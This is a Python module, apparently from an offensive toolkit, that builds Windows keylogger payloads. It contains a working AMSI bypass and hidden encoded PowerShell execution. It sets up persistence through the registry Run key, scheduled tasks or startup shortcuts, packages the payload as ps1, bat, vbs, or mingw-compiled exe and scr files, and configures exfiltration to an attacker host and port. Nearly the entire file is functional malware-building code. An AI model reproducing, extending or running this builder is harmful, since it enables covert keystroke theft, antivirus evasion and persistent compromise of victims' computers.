import base64, os, secrets, shutil, subprocess, tempfile
from pathlib import Path
from core.colors import Colors

_TPL = Path(__file__).resolve().parent.parent / "templates"

def _read(name):
    p = _TPL / name
    return p.read_text(encoding="utf-8", errors="ignore") if p.exists() else None

def _sub(t, ctx):
    for k, v in ctx.items(): t = t.replace("{{"+k+"}}", str(v))
    return t

def _persist(kind, tname, b64):
    if kind == "run-key":
        return f"try{{Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name '{tname}' -Value 'powershell -w hidden -nop -ep bypass -enc {b64}'}}catch{{}}\n"
    if kind == "sched-task":
        return f"try{{Register-ScheduledTask -TaskName '{tname}' -Action (New-ScheduledTaskAction -Execute powershell.exe -Argument '-w hidden -nop -ep bypass -enc {b64}') -Trigger (New-ScheduledTaskTrigger -AtLogOn) -Force | Out-Null}}catch{{}}\n"
    if kind == "startup":
        return f"try{{$s=(New-Object -ComObject WScript.Shell).CreateShortcut((Join-Path ([Environment]::GetFolderPath('Startup')) '{tname}.lnk'));$s.TargetPath='powershell.exe';$s.Arguments='-w hidden -nop -ep bypass -enc {b64}';$s.Save()}}catch{{}}\n"
    return ""

def _b64(s): return base64.b64encode(s.encode("utf-16le")).decode()

def build(engine, target, platform, payload_type, exfil, lhost, lport, interval_ms, persistence, amsi_bypass):
    out_dir = os.path.join(engine.loot.dir, "keylogger") if engine.loot else os.path.join(engine.cfg.loot_dir(), target, "keylogger")
    os.makedirs(out_dir, exist_ok=True)
    sid = secrets.token_hex(4); tname = "Sys" + secrets.token_hex(3)
    amsi = "$a='System.Management.Automation.A';$b='msiUtils';[Ref].Assembly.GetType(\"$a$b\").GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\n" if amsi_bypass else ""
    tpl = _read("kl_ps1.ps1")
    if not tpl:
        tpl = "$s='{{SID}}';while($true){try{Start-Sleep -Milliseconds {{INTERVAL_MS}}}catch{}}\n"
    base_ctx = {"AMSI_BYPASS": amsi, "PERSIST": "", "LHOST": lhost, "LPORT": str(lport), "INTERVAL_MS": str(interval_ms), "EXFIL": exfil, "TASK_NAME": tname, "SID": sid}
    pass1 = _sub(tpl, base_ctx)
    pblock = _persist(persistence, tname, _b64(pass1))
    ps1 = _sub(tpl, {**base_ctx, "PERSIST": pblock})
    b64 = _b64(ps1)
    types = ["ps1","bat","vbs","exe","scr"] if payload_type == "all" else [payload_type]
    built = {}
    for t in types:
        p = None
        if t == "ps1":
            p = os.path.join(out_dir, f"kl_{sid}.ps1"); open(p, "w", encoding="utf-8").write(ps1)
        elif t == "bat":
            body = _sub(_read("kl_bat.bat") or "start /b powershell -w hidden -nop -ep bypass -enc {{B64_PS1}}\n", {"B64_PS1": b64})
            p = os.path.join(out_dir, f"kl_{sid}.bat"); open(p, "w", encoding="utf-8", newline="\r\n").write(body)
        elif t == "vbs":
            body = _sub(_read("kl_vbs.vbs") or "CreateObject(\"WScript.Shell\").Run \"powershell -w hidden -nop -ep bypass -enc {{B64_PS1}}\",0,False\n", {"B64_PS1": b64})
            p = os.path.join(out_dir, f"kl_{sid}.vbs"); open(p, "w", encoding="utf-8", newline="\r\n").write(body)
        elif t in ("exe", "scr"):
            cc = _read("kl_stub.c") or "#include <windows.h>\nint WINAPI WinMain(HINSTANCE h,HINSTANCE p,LPSTR l,int n){WinExec(\"powershell -w hidden -nop -ep bypass -enc {{B64_PS1}}\",0);return 0;}\n"
            src = _sub(cc, {"B64_PS1": b64})
            mingw = engine.cfg.resolve_tool("mingw") or shutil.which("x86_64-w64-mingw32-gcc")
            if mingw:
                tc = os.path.join(tempfile.gettempdir(), f"kl_{sid}.c"); open(tc, "w", encoding="utf-8").write(src)
                out = os.path.join(out_dir, f"kl_{sid}.{t}")
                try:
                    subprocess.run([mingw, "-O2", "-s", "-mwindows", "-o", out, tc], capture_output=True, timeout=90)
                    if os.path.exists(out): p = out
                except Exception: pass
                try: os.remove(tc)
                except Exception: pass
        if p: built[t] = p
    if not built:
        Colors.err("kl_builder: nothing built"); return None
    first = next(iter(built.values()))
    engine.find(title=f"Keylogger payload built: {payload_type}", severity="info", module="kl_builder", target=target, description=f"exfil={exfil} {lhost}:{lport} persist={persistence}", evidence=str(list(built.keys())), source="kl_builder")
    return {"path": first, "size": os.path.getsize(first), "platform": platform, "payload_type": payload_type, "exfil": exfil, "lhost": lhost, "lport": int(lport), "interval_ms": int(interval_ms), "persistence": persistence, "sid": sid, "target": target, "all_paths": built}
